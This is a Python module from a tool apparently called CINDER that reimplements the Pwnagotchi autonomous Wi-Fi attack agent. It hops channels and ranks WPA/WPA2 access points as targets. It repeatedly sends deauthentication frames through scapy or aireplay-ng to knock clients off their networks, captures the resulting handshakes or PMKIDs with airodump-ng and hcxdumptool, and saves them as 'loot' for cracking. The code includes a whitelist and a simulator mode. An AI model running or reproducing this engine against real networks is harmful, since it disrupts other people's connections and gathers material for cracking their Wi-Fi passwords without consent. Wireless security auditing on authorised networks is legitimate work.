"""Native Pwnagotchi-style autonomous WPA handshake hunter.

Pwnagotchi is an autonomous Wi-Fi agent: it hops channels, finds WPA/WPA2
access points and clients, deauthenticates clients to force a reconnect, and
keeps the resulting handshakes.  This module implements that behaviour inside
CINDER with the tools already shipped in the image (``iw``, ``airodump-ng``,
``aireplay-ng``/scapy, ``hcxdumptool`` and ``hcxpcapngtool``).  It does not run
the upstream bettercap/TensorFlow runtime, which does not install on the
CardputerZero's Kali/Python stack.

The engine only runs after the operator explicitly arms it from the screen and
needs a monitor-capable adapter with injection support.  Captures live under
``/var/lib/cinder/loot/handshakes/pwnagotchi`` so the existing Loot and
cracking screens can use them.
"""

from __future__ import annotations

import csv
import datetime as dt
import json
import re
import socket
import subprocess
import threading
import time
from collections import deque
from dataclasses import dataclass, field
from pathlib import Path

from . import radio, recon, scalpel
from .capability import run, tool

BSSID_RE = re.compile(r"^[0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5}$")
BROADCAST = "ff:ff:ff:ff:ff:ff"

#: The faces keep the Pwnagotchi mood vocabulary while staying legible on the
#: 320x170 panel and in the DejaVu font shipped with CINDER.
FACES = {
    "sleep": "(-_-) zZ",
    "awake": "(o_o)",
    "looking": "(o_o)?",
    "look_l": "(o_o )",
    "intense": "(>_<)",
    "cool": "(⌐■_■)",
    "happy": "(^_^)",
    "excited": "(^o^)",
    "grateful": "(^‿^)",
    "bored": "(-__-)",
    "lonely": "(T_T)",
    "sad": "(;_;)",
    "angry": "(>_<' )",
    "broken": "(x_x)",
    "debug": "(#__#)",
}

FACE_FOR_MOOD = {
    "sleep": "sleep",
    "awake": "awake",
    "looking": "looking",
    "intense": "intense",
    "cool": "cool",
    "happy": "happy",
    "excited": "excited",
    "grateful": "grateful",
    "bored": "bored",
    "lonely": "lonely",
    "sad": "sad",
    "angry": "angry",
    "broken": "broken",
}

BAND_CHOICES = ("2.4", "2.4/5")
WHITELIST_SPLIT = re.compile(r"[,;\n]+")
MAX_LOG_LINES = 12
STALE_AP_SECONDS = 110.0
RETRY_SECONDS = 140.0


def _clamp(value, default: int, low: int, high: int) -> int:
    try:
        number = int(value)
    except (TypeError, ValueError):
        return default
    return max(low, min(high, number))


def _bands_from_setting(value: str) -> set[str]:
    text = str(value or "").strip().lower().replace(" ", "")
    if text in ("2.4", "2g", "24"):
        return {"2.4"}
    if text in ("2.4/5", "2.4+5", "dual", "both", "all", ""):
        return {"2.4", "5"}
    return {"2.4", "5"}


def _whitelist(value: str) -> list[str]:
    return [part.strip().lower() for part in WHITELIST_SPLIT.split(str(value or ""))
            if part.strip()]


@dataclass
class Config:
    bands: set[str] = field(default_factory=lambda: {"2.4", "5"})
    whitelist: list[str] = field(default_factory=list)
    deauth: bool = True
    epoch_seconds: int = 20
    capture_seconds: int = 18
    max_targets: int = 2
    dwell: float = 0.35

    @property
    def channels(self) -> list[int]:
        return recon.channels_for(self.bands)


def config_from_settings(settings) -> Config:
    """Build engine settings from the persisted CINDER settings."""
    get = getattr
    return Config(
        bands=_bands_from_setting(get(settings, "pwnagotchi_bands", "2.4/5")),
        whitelist=_whitelist(get(settings, "pwnagotchi_whitelist", "")),
        deauth=bool(get(settings, "pwnagotchi_deauth", True)),
        epoch_seconds=_clamp(get(settings, "pwnagotchi_epoch_seconds", 20),
                             20, 10, 180),
        capture_seconds=_clamp(get(settings, "pwnagotchi_capture_seconds", 18),
                               18, 8, 90),
        max_targets=_clamp(get(settings, "pwnagotchi_max_targets", 2),
                           2, 1, 5),
    )


@dataclass
class Target:
    ssid: str
    bssid: str
    channel: str
    security: str
    signal: int = 0
    clients: list[str] = field(default_factory=list)

    @property
    def display(self) -> str:
        return self.ssid or "<hidden>"

    @property
    def detail(self) -> str:
        return (f"{self.signal}% ch{self.channel} {self.security} "
                f"{len(self.clients)}c")

    def scalpel_target(self) -> scalpel.Target:
        return scalpel.Target(self.ssid, self.bssid, self.channel,
                              self.security, self.signal, len(self.clients))


def _is_whitelisted(ap: recon.AP, whitelist: list[str]) -> bool:
    ssid = (ap.ssid or "").strip().lower()
    bssid = (ap.bssid or "").strip().lower()
    for entry in whitelist:
        if not entry:
            continue
        if ssid and ssid == entry:
            return True
        if ":" in entry and bssid.startswith(entry):
            return True
    return False


def select_targets(aps: list[recon.AP], attempted: dict[str, float],
                   whitelist: list[str], now: float,
                   retry_seconds: float = RETRY_SECONDS) -> list[Target]:
    """Return WPA/WPA2 targets ordered by usefulness, excluding retries."""
    rows: list[Target] = []
    for ap in aps:
        if not BSSID_RE.match(ap.bssid or ""):
            continue
        if _is_whitelisted(ap, whitelist):
            continue
        if not ap.channel or not str(ap.channel).isdigit():
            continue
        if now - ap.last_seen > STALE_AP_SECONDS:
            continue
        supported, _why = scalpel.security_supported(ap.security)
        if not supported:
            continue
        seen = attempted.get(ap.bssid.lower())
        if seen is not None and now - seen < retry_seconds:
            continue
        clients = sorted(client for client in ap.clients
                         if BSSID_RE.match(client or ""))
        rows.append(Target(
            ssid=ap.ssid or "", bssid=ap.bssid.lower(),
            channel=str(ap.channel), security=ap.security or "",
            signal=ap.signal, clients=clients,
        ))
    rows.sort(key=lambda row: (not row.clients, -len(row.clients),
                               -row.signal, row.ssid.lower(), row.bssid))
    return rows


class _JobLog:
    """Small logger compatible with the helpers expecting a job object."""

    def __init__(self, engine: "PwnagotchiEngine"):
        self.engine = engine

    def log(self, line: str) -> None:
        self.engine.log(line)


class PwnagotchiEngine:
    def __init__(self, paths, settings=None, sim: bool = False) -> None:
        self.paths = paths
        self.sim = bool(sim)
        self._settings = settings
        self.config = config_from_settings(settings)
        self._lock = threading.RLock()
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._capture_thread: threading.Thread | None = None
        self._sock: socket.socket | None = None
        self._lease = False
        self._iface = ""
        self._created = ""
        self._state = "idle"
        self._face = "sleep"
        self._mood = "sleep"
        self._target = ""
        self._last = ""
        self._last_pwnd = ""
        self._error = ""
        self._channel = ""
        self._epoch = 0
        self._pwnd = 0
        self._handshakes = 0
        self._ap_count = 0
        self._client_count = 0
        self._started = 0.0
        self._aps: dict[str, recon.AP] = {}
        self._clients: dict[str, recon.Client] = {}
        self._attempted: dict[str, float] = {}
        self._home_whitelist: list[str] = []
        self._logs: deque[str] = deque(maxlen=MAX_LOG_LINES)
        self._radio_cache = (0.0, False, "probing radio")
        self._failed_channels: set[str] = set()
        self.revision = 0

    # -- paths -----------------------------------------------------------
    @property
    def loot_root(self) -> Path:
        return Path(self.paths.data) / "loot" / "pwnagotchi"

    @property
    def handshake_dir(self) -> Path:
        return scalpel.handshake_dir(Path(self.paths.data)) / "pwnagotchi"

    @property
    def session_path(self) -> Path:
        return self.loot_root / "session.json"

    @property
    def pwned_csv(self) -> Path:
        return self.loot_root / "pwned.csv"

    # -- status ----------------------------------------------------------
    @property
    def running(self) -> bool:
        thread = self._thread
        return thread is not None and thread.is_alive()

    def log(self, line: str) -> None:
        text = str(line).strip()
        if not text:
            return
        with self._lock:
            self._logs.append(text)
            self._last = text
            self.revision += 1

    def _set_state(self, state: str, mood: str | None = None) -> None:
        with self._lock:
            self._state = state
            if mood:
                self._mood = mood
                self._face = FACE_FOR_MOOD.get(mood, "awake")
            self.revision += 1

    def radio_status(self, refresh: bool = False) -> tuple[bool, str]:
        if self.sim:
            return True, "simulator (no radio)"
        now = time.monotonic()
        with self._lock:
            stamp, ok, detail = self._radio_cache
        if not refresh and now - stamp < 3.0:
            return ok, detail
        ok, detail = False, "attach ALFA AWUS036ACS (monitor + injection)"
        try:
            rows = radio.interface_rows()
        except Exception as exc:  # noqa: BLE001 - UI must stay alive
            rows = []
            detail = f"radio probe failed: {exc}"
        else:
            monitor = [row for row in rows
                       if row.get("monitor") and not row.get("default")]
            usb = [row for row in rows if row.get("usb") and not row.get("default")]
            if monitor:
                row = monitor[0]
                driver = row.get("driver") or "monitor"
                ok = True
                detail = f"{row.get('name')} · {driver}"
            elif usb:
                row = usb[0]
                detail = (f"{row.get('name')} present but monitor mode is "
                          "not available")
        with self._lock:
            self._radio_cache = (now, ok, detail)
        return ok, detail

    def status(self) -> dict:
        ok, radio_detail = self.radio_status()
        with self._lock:
            uptime = (max(0.0, time.time() - self._started)
                      if self._started else 0.0)
            return {
                "running": self.running,
                "state": self._state,
                "face": FACES.get(self._face, self._face),
                "mood": self._mood,
                "iface": self._iface,
                "channel": self._channel,
                "aps": self._ap_count,
                "clients": self._client_count,
                "pwnd": self._pwnd,
                "handshakes": self._handshakes,
                "epoch": self._epoch,
                "target": self._target,
                "last": self._last,
                "last_pwnd": self._last_pwnd,
                "uptime": int(uptime),
                "error": self._error,
                "logs": list(self._logs)[-5:],
                "radio": ok,
                "radio_detail": radio_detail,
                "bands": "2.4" if self.config.bands == {"2.4"} else "2.4/5",
                "band_label": "2.4" if self.config.bands == {"2.4"} else "2.4/5",
                "whitelist": len(self._whitelist_all()),
                "deauth": self.config.deauth,
                "revision": self.revision,
            }

    def reload_settings(self, settings=None) -> None:
        if settings is not None:
            self._settings = settings
        self.config = config_from_settings(self._settings)
        with self._lock:
            self.revision += 1

    # -- lifecycle -------------------------------------------------------
    def start(self) -> tuple[bool, str]:
        with self._lock:
            if self.running:
                return False, "Pwnagotchi is already armed"
            ok, detail = self.radio_status(refresh=True)
            if not ok:
                self._error = detail
                return False, detail
            self._stop.clear()
            self._error = ""
            self._state = "starting"
            self._face = "awake"
            self._mood = "awake"
            self._target = ""
            self._last = ""
            self._last_pwnd = ""
            self._channel = ""
            self._epoch = 0
            self._pwnd = 0
            self._handshakes = 0
            self._ap_count = 0
            self._client_count = 0
            self._started = time.time()
            self._aps.clear()
            self._clients.clear()
            self._attempted.clear()
            self._home_whitelist = []
            self._failed_channels.clear()
            self._logs.clear()
            self.revision += 1
            self._thread = threading.Thread(
                target=self._run, name="cinder-pwnagotchi", daemon=True)
            self._thread.start()
            return True, "arming Pwnagotchi"

    def stop(self, wait: float = 2.0) -> None:
        self._stop.set()
        with self._lock:
            if self.running and self._state != "error":
                self._state = "stopping"
            self.revision += 1
        thread = self._thread
        if (thread is not None and thread.is_alive()
                and thread is not threading.current_thread()):
            thread.join(timeout=max(0.0, wait))

    # -- worker ----------------------------------------------------------
    def _run(self) -> None:
        try:
            if self.sim:
                self._run_sim()
                return
            if not self._setup():
                return
            self._set_state("ready", "awake")
            self.log("ARMED · autonomous WPA capture")
            self._run_auto()
        except Exception as exc:  # noqa: BLE001 - surface failures on screen
            self._error = f"{type(exc).__name__}: {exc}"
            self.log("!" + self._error)
            self._set_state("error", "broken")
        finally:
            self._cleanup()

    def _setup(self) -> bool:
        held = radio.acquire("pwnagotchi")
        if not held.ok:
            self._error = f"radio busy with {held.holder}"
            self.log("!" + self._error)
            self._set_state("error", "broken")
            return False
        self._lease = True
        if self._stop.is_set():
            return False
        try:
            recon.ensure_driver_ready()
        except Exception as exc:  # noqa: BLE001 - adapter may still work
            self.log(f"driver warmup: {exc}")
        mon, created, error = recon.ensure_monitor()
        if not mon:
            self._error = error or "no monitor-capable Wi-Fi adapter"
            self.log("!" + self._error)
            self._set_state("error", "broken")
            return False
        self._iface = mon
        self._created = created
        run(["ip", "link", "set", mon, "up"], timeout=6)
        try:
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                                 socket.htons(0x0003))
            sock.bind((mon, 0))
            sock.settimeout(0.25)
        except OSError as exc:
            self._error = f"cannot open {mon}: {exc}"
            self.log("!" + self._error)
            self._set_state("error", "broken")
            return False
        self._sock = sock
        self._capture_thread = threading.Thread(
            target=self._capture_loop, name="cinder-pwnagotchi-capture",
            daemon=True)
        self._capture_thread.start()
        self.log(f"monitor {mon}" + (f" from {created}" if created else ""))
        home = self._home_identity()
        if home:
            self.log("whitelisted home " + ", ".join(home[:2]))
        return True

    def _cleanup(self) -> None:
        self._stop.set()
        sock, self._sock = self._sock, None
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
        thread, self._capture_thread = self._capture_thread, None
        if (thread is not None and thread.is_alive()
                and thread is not threading.current_thread()):
            thread.join(timeout=1.5)
        if not self.sim and self._iface:
            try:
                if self._created:
                    run(["airmon-ng", "stop", self._iface], timeout=25)
                    if self._iface == self._created:
                        run(["ip", "link", "set", self._iface, "down"],
                            timeout=5)
                        run(["iw", "dev", self._iface, "set", "type",
                             "managed"], timeout=8)
                    elif Path(f"/sys/class/net/{self._iface}").exists():
                        run(["iw", "dev", self._iface, "del"], timeout=8)
                    run(["ip", "link", "set", self._created, "up"], timeout=8)
                    run(["nmcli", "dev", "set", self._created, "managed", "yes"],
                        timeout=8)
                else:
                    recon.restore_monitor_to_managed()
            except Exception:  # noqa: BLE001 - best effort restore
                pass
        if self._lease:
            radio.release("pwnagotchi")
            self._lease = False
        self._iface = ""
        self._created = ""
        with self._lock:
            if self._state != "error":
                self._state = "idle"
                self._mood = "sleep"
                self._face = "sleep"
            self.revision += 1

    # -- auto loop -------------------------------------------------------
    def _run_auto(self) -> None:
        while not self._stop.is_set():
            epoch_started = time.monotonic()
            deadline = epoch_started + max(10, self.config.epoch_seconds)
            targets = self._sweep()
            with self._lock:
                self._epoch += 1
                self.revision += 1
            if not targets:
                mood = "bored" if self._ap_count else "lonely"
                self._set_state("recon", mood)
                self.log("no WPA target in sweep")
                self._stop.wait(1.5)
                continue
            captured = 0
            for target in targets[:self.config.max_targets]:
                if self._stop.is_set():
                    break
                if captured and time.monotonic() >= deadline:
                    break
                if self._hunt(target):
                    captured += 1
            if captured:
                self._set_state("ready", "happy")
            else:
                self._set_state("recon", "sad")
            self._stop.wait(1.0)

    def _sweep(self) -> list[Target]:
        self._set_state("recon", "looking")
        channels = self.config.channels
        for channel in channels:
            if self._stop.is_set():
                return []
            self._set_channel(str(channel))
            self._stop.wait(self.config.dwell)
        self._prune()
        with self._lock:
            aps = [recon.AP(
                bssid=ap.bssid, ssid=ap.ssid, channel=ap.channel,
                frequency=ap.frequency, dbm=ap.dbm, security=ap.security,
                packets=ap.packets, beacons=ap.beacons,
                first_seen=ap.first_seen, last_seen=ap.last_seen,
                clients=set(ap.clients),
            ) for ap in self._aps.values()]
            attempted = dict(self._attempted)
        targets = select_targets(aps, attempted, self._whitelist_all(), time.time())
        if targets:
            self.log(f"sweep {len(aps)} APs · {len(targets)} targets")
        return targets

    def _hunt(self, target: Target) -> bool:
        if self._stop.is_set():
            return False
        self._set_state("hunt", "intense")
        with self._lock:
            self._target = f"{target.display} {target.bssid}"
            self.revision += 1
        self._set_channel(target.channel)
        self.log(f"> {target.display} {target.bssid} ch{target.channel} "
                 f"{len(target.clients)}c")
        stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
        prefix = (self.handshake_dir /
                  f"pwnagotchi-{stamp}-{target.bssid.replace(':', '')}")
        try:
            prefix.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        except OSError as exc:
            self.log(f"!loot dir: {exc}")
            return False
        argv = scalpel.build_airodump_argv(
            self._iface, target.scalpel_target(), prefix)
        proc = None
        found: Path | None = None
        try:
            proc = subprocess.Popen(
                argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL, start_new_session=True)
        except OSError as exc:
            self.log(f"!airodump-ng: {exc}")
            return False
        started = time.monotonic()
        next_deauth = started + 0.8
        next_check = started + 2.4
        try:
            while not self._stop.is_set():
                now = time.monotonic()
                if now - started >= self.config.capture_seconds:
                    break
                if proc.poll() is not None:
                    self.log("!airodump-ng exited")
                    break
                if now >= next_deauth:
                    self._deauth(target)
                    next_deauth = now + 3.5
                if now >= next_check:
                    found, _why = scalpel.find_handshake(prefix)
                    if found is not None:
                        break
                    next_check = now + 2.4
                self._stop.wait(0.2)
        finally:
            self._stop_process(proc)
        if found is not None:
            self._record_capture(target, found, "handshake")
            return True
        if self.config.deauth:
            pmkid = self._pmkid(target, prefix)
            if pmkid is not None:
                self._record_capture(target, pmkid, "pmkid")
                return True
        with self._lock:
            self._attempted[target.bssid] = time.time()
            self.revision += 1
        self.log(f"- no capture {target.display}")
        return False

    def _pmkid(self, target: Target, prefix: Path) -> Path | None:
        if tool("hcxdumptool") is None or tool("hcxpcapngtool") is None:
            return None
        try:
            channel = int(target.channel)
        except (TypeError, ValueError):
            return None
        band = "a" if channel <= 14 else "b"
        pcap = prefix.with_name("pmkid-" + prefix.name.split("-", 1)[-1] + ".pcapng")
        argv = ["hcxdumptool", "-i", self._iface,
                "-c", f"{channel}{band}", "-w", str(pcap), "--rds=1"]
        self.log(f"  PMKID {target.display} ch{channel}")
        try:
            proc = subprocess.Popen(
                argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL, start_new_session=True)
        except OSError as exc:
            self.log(f"!hcxdumptool: {exc}")
            return None
        started = time.monotonic()
        next_deauth = started + 0.8
        try:
            while not self._stop.is_set():
                now = time.monotonic()
                if now - started >= max(8, self.config.capture_seconds - 6):
                    break
                if proc.poll() is not None:
                    break
                if now >= next_deauth:
                    self._deauth(target)
                    next_deauth = now + 3.5
                self._stop.wait(0.2)
        finally:
            self._stop_process(proc)
        if not pcap.exists() or pcap.stat().st_size == 0:
            return None
        hash_path = pcap.with_suffix(".22000")
        run(["hcxpcapngtool", "-o", str(hash_path), str(pcap)], timeout=60)
        if hash_path.exists() and hash_path.stat().st_size > 0:
            self.log(f"+ PMKID {target.display}")
            return pcap
        return None

    # -- capture helpers -------------------------------------------------
    def _record_capture(self, target: Target, capture: Path, kind: str) -> None:
        try:
            scalpel.export_handshake(capture, _JobLog(self))
        except Exception as exc:  # noqa: BLE001 - raw capture is still valid
            self.log(f"export: {exc}")
        now = time.time()
        with self._lock:
            self._pwnd += 1
            self._handshakes += 1
            self._last_pwnd = target.display
            self._attempted[target.bssid] = now
            self.revision += 1
        self._append_pwned(target, capture, kind)
        self._save_session()
        self._set_state("pwnd", "excited")
        self.log(f"+ PWND {target.display} ({kind})")
        self._stop.wait(1.2)

    def _append_pwned(self, target: Target, capture: Path, kind: str) -> None:
        if self.sim:
            return
        try:
            self.loot_root.mkdir(parents=True, exist_ok=True, mode=0o700)
            new = not self.pwned_csv.exists()
            with self.pwned_csv.open("a", encoding="utf-8", newline="") as fp:
                writer = csv.writer(fp)
                if new:
                    writer.writerow(["timestamp", "ssid", "bssid", "channel",
                                     "kind", "capture"])
                writer.writerow([
                    dt.datetime.now().isoformat(timespec="seconds"),
                    target.ssid, target.bssid, target.channel, kind,
                    str(capture),
                ])
        except OSError as exc:
            self.log(f"!loot csv: {exc}")

    def _save_session(self) -> None:
        if self.sim:
            return
        with self._lock:
            data = {
                "updated": dt.datetime.now().isoformat(timespec="seconds"),
                "epoch": self._epoch,
                "pwnd": self._pwnd,
                "handshakes": self._handshakes,
                "aps": self._ap_count,
                "clients": self._client_count,
                "last_pwnd": self._last_pwnd,
                "iface": self._iface,
                "bands": "2.4" if self.config.bands == {"2.4"} else "2.4/5",
            }
        try:
            self.loot_root.mkdir(parents=True, exist_ok=True, mode=0o700)
            tmp = self.session_path.with_suffix(".tmp")
            tmp.write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")
            tmp.replace(self.session_path)
        except OSError as exc:
            self.log(f"!session: {exc}")

    def _deauth(self, target: Target) -> None:
        if not self.config.deauth:
            return
        peers = target.clients[:8] or [BROADCAST]
        try:
            from scapy.all import Dot11, Dot11Deauth, RadioTap, sendp
        except Exception:  # noqa: BLE001 - fall back to aireplay-ng
            sendp = None
        if sendp is not None:
            try:
                packets = [
                    RadioTap() /
                    Dot11(type=0, subtype=12, addr1=peer,
                          addr2=target.bssid, addr3=target.bssid) /
                    Dot11Deauth(reason=7)
                    for peer in peers
                ]
                sendp(packets, iface=self._iface, count=2, inter=0.05,
                      verbose=False)
                return
            except Exception as exc:  # noqa: BLE001 - try aireplay
                self.log(f"scapy deauth: {exc}")
        argv = ["aireplay-ng", "--deauth", "4", "-a", target.bssid]
        if peers[0] != BROADCAST:
            argv += ["-c", peers[0]]
        argv.append(self._iface)
        run(argv, timeout=12)

    # -- capture thread --------------------------------------------------
    def _capture_loop(self) -> None:
        sock = self._sock
        if sock is None:
            return
        while not self._stop.is_set():
            try:
                data = sock.recv(65535)
            except socket.timeout:
                continue
            except OSError:
                if self._stop.is_set():
                    break
                self._stop.wait(0.4)
                continue
            event = recon.parse_frame(data)
            if event:
                self._ingest(event)

    def _ingest(self, event: dict) -> None:
        now = event.get("ts") or time.time()
        bssid = (event.get("bssid") or "").lower()
        client = (event.get("client") or "").lower()
        ssid = event.get("ssid") or ""
        channel = event.get("channel") or ""
        dbm = event.get("dbm")
        with self._lock:
            if bssid and bssid != BROADCAST:
                ap = self._aps.get(bssid)
                if ap is None:
                    ap = recon.AP(bssid=bssid, first_seen=now)
                    self._aps[bssid] = ap
                ap.last_seen = now
                ap.packets += 1
                if event.get("kind") in ("beacon", "probe_resp"):
                    ap.beacons += 1
                if ssid:
                    ap.ssid = ssid
                if channel:
                    ap.channel = channel
                if event.get("frequency"):
                    ap.frequency = event["frequency"]
                if dbm is not None:
                    ap.dbm = dbm
                if event.get("security"):
                    ap.security = event["security"]
                if client:
                    ap.clients.add(client)
            if client and client != BROADCAST:
                row = self._clients.get(client)
                if row is None:
                    row = recon.Client(mac=client, first_seen=now)
                    self._clients[client] = row
                row.last_seen = now
                row.packets += 1
                if dbm is not None:
                    row.dbm = dbm
                if channel:
                    row.channel = channel
                if bssid:
                    row.bssid = bssid
                    ap = self._aps.get(bssid)
                    if ap is not None and ap.ssid:
                        row.ssid = ap.ssid
            if ssid and bssid and event.get("kind") in ("assoc_req", "reassoc_req"):
                ap = self._aps.get(bssid)
                if ap is not None and not ap.ssid:
                    ap.ssid = ssid
            self._ap_count = len(self._aps)
            self._client_count = len(self._clients)

    def _prune(self) -> None:
        cutoff = time.time() - STALE_AP_SECONDS
        with self._lock:
            for bssid in [key for key, ap in self._aps.items()
                          if ap.last_seen < cutoff]:
                del self._aps[bssid]
            for mac in [key for key, row in self._clients.items()
                        if row.last_seen < cutoff]:
                del self._clients[mac]
            for ap in self._aps.values():
                ap.clients.intersection_update(self._clients)
            for bssid in [key for key, at in self._attempted.items()
                          if time.time() - at > RETRY_SECONDS * 2]:
                del self._attempted[bssid]
            self._ap_count = len(self._aps)
            self._client_count = len(self._clients)
            self.revision += 1

    # -- helpers ---------------------------------------------------------
    def _set_channel(self, channel: str) -> None:
        if not self._iface or not channel or channel in self._failed_channels:
            return
        rc, out, err = run(["iw", "dev", self._iface, "set", "channel",
                            str(channel)], timeout=3)
        if rc == 0:
            with self._lock:
                self._channel = str(channel)
            return
        self._failed_channels.add(str(channel))
        detail = (err or out).strip()
        if detail:
            self.log(f"!channel {channel}: {detail[:44]}")

    def _home_identity(self) -> list[str]:
        iface = radio.default_iface()
        if not iface:
            return []
        rc, out, _err = run(["iw", "dev", iface, "link"], timeout=4)
        if rc != 0:
            return []
        values: list[str] = []
        match = re.search(r"SSID:\s*(.+)", out)
        if match:
            values.append(match.group(1).strip().lower())
        match = re.search(r"Connected to\s+([0-9a-fA-F:]{17})", out)
        if match:
            values.append(match.group(1).lower())
        self._home_whitelist = values
        return values

    def _whitelist_all(self) -> list[str]:
        return list(dict.fromkeys(self.config.whitelist + self._home_whitelist))

    def _stop_process(self, proc) -> None:
        if proc is None:
            return
        try:
            proc.terminate()
            proc.wait(timeout=3)
        except (OSError, subprocess.TimeoutExpired):
            try:
                proc.kill()
            except OSError:
                pass

    def loot_lines(self) -> list[str]:
        status = self.status()
        lines = [
            "# Pwnagotchi loot",
            f"state       {status['state']}",
            f"epochs      {status['epoch']}",
            f"pwnd        {status['pwnd']}",
            f"handshakes  {status['handshakes']}",
            f"last        {status['last_pwnd'] or '-'}",
            f"folder      {self.handshake_dir}",
            f"log         {self.pwned_csv}",
            "",
            "# captured files",
        ]
        try:
            files = sorted((path for path in self.handshake_dir.rglob("*")
                            if path.is_file()),
                           key=lambda path: path.stat().st_mtime,
                           reverse=True)
        except OSError:
            files = []
        if not files:
            lines.append("(none yet)")
        for path in files[:24]:
            try:
                size = scalpel.human_size(path)
            except OSError:
                size = "?"
            lines.append(f"{size:>8}  {path.name}")
        return lines

    # -- simulator -------------------------------------------------------
    def _run_sim(self) -> None:
        self._iface = "sim0"
        self._set_state("ready", "awake")
        self.log("simulator ARM · no radio traffic")
        tick = 0
        while not self._stop.is_set():
            tick += 1
            with self._lock:
                self._channel = str((1, 6, 11, 36)[tick % 4])
                self._ap_count = 4 + tick % 5
                self._client_count = 2 + tick % 7
                self.revision += 1
            if tick % 4 == 0:
                with self._lock:
                    self._epoch += 1
            if tick % 7 == 0:
                with self._lock:
                    self._pwnd += 1
                    self._handshakes += 1
                    self._last_pwnd = "FIELD-LAB"
                    self.revision += 1
                self._set_state("pwnd", "excited")
                self.log("+ PWND FIELD-LAB (simulator)")
                self._stop.wait(1.2)
                self._set_state("recon", "happy")
            self._stop.wait(1.0)
        with self._lock:
            self._state = "idle"
            self._mood = "sleep"
            self._face = "sleep"
            self._iface = ""
            self.revision += 1
